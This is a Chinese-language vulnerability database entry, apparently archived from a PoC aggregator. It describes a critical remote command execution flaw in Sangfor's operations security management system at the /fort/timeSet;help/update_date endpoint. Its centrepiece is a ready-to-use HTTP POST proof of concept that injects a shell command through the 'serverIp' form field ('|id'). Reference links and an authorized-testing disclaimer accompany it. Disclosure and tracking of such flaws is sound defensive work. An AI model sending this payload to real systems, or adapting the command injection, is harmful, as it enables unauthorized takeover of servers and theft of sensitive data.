---
title: 深信服运维安全管理系统 /fort/timeSet;help/update_date 代码执行漏洞
cve: ''
severity: 严重
type: 代码执行
vendor: 深信服
product: 深信服运维安全管理系统
published: '2026-03-27'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/EYa7ui0R_rhpa-tvTa5gYlRI_4q-eGpBlks8O1BkClamd-U5A3JB1IgYT3y9FqqLj5Z5GHBhL6FHsqp0EzR8CLiFMIiCODoycRVBKKJ-w1DF8_h-YnO4-_obaT6IF0TgKr8UFO8aw7SpyFyppws
references:
- https://mrxn.net/jswz/sangfor_osm-timeSet-update_date-rce.html
- https://www.gm7.org/archives/802
- https://cn-sec.com/archives/5076960.html
- https://www.secrss.com/articles/85117
- https://cve.imfht.com/detail/CVE-2025-12916
- https://mrxn.net/jswz/sangfor-osm-system-portal_login-rce.html
- https://www.xtcaq.com/nd.jsp?id=10264
- https://security.zone.ci/secarticles/wx/497699.html
- https://www.gm7.org/archives/42322
---

# 深信服运维安全管理系统 /fort/timeSet;help/update_date 代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EYa7ui0R_rhpa-tvTa5gYlRI_4q-eGpBlks8O1BkClamd-U5A3JB1IgYT3y9FqqLj5Z5GHBhL6FHsqp0EzR8CLiFMIiCODoycRVBKKJ-w1DF8_h-YnO4-_obaT6IF0TgKr8UFO8aw7SpyFyppws) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：代码执行
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2026-03-27
- **PoC 状态**：Public

## 描述

该漏洞是运维安全管理系统 /fort/timeSet;help/update_date 接口存在远程命令执行漏洞，攻击者可通过构造恶意请求，在目标服务器上执行任意命令，导致服务器被控制和敏感数据泄露，危害极大。

## PoC

```http
POST /fort/timeSet;help/update_date HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 12

serverIp=|id
```

独立文件：[`pocs/2026/2026_深信服运维安全管理系统-fort-timeset-help-update-date-代码执行漏洞.http`](../../pocs/2026/2026_深信服运维安全管理系统-fort-timeset-help-update-date-代码执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/sangfor_osm-timeSet-update_date-rce.html
- https://www.gm7.org/archives/802
- https://cn-sec.com/archives/5076960.html
- https://www.secrss.com/articles/85117
- https://cve.imfht.com/detail/CVE-2025-12916
- https://mrxn.net/jswz/sangfor-osm-system-portal_login-rce.html
- https://www.xtcaq.com/nd.jsp?id=10264
- https://security.zone.ci/secarticles/wx/497699.html
- https://www.gm7.org/archives/42322
